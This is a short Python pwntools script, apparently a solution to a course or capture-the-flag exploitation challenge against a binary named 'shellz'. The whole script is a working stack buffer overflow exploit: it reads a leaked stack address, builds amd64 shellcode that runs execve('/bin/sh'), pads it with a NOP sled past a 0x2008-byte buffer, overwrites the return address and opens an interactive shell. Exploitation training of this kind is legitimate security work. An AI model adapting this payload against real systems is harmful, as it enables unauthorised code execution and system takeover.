from pwn import *

host = "6447.lol"
port = "3002"
local = "./shellz"

p = process(local)
# p = remote(host, port)
context.arch = "amd64"

p.recvuntil(b'address: ')
ext = p.recvline().strip()
log.info(f"{ext}")
leak = int(ext, 16)
log.info(f"{hex(leak)}")

binsh = u64(b'/bin/sh\x00')

shellcode = asm(f"""
							mov rax, {binsh}
							push rax

							mov rax, 0x3b
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall
""")
buffer_size = 0x2000 + 8
payload = shellcode.rjust(buffer_size, b'\x90') + p64(leak)

p.sendline(payload)
p.interactive()
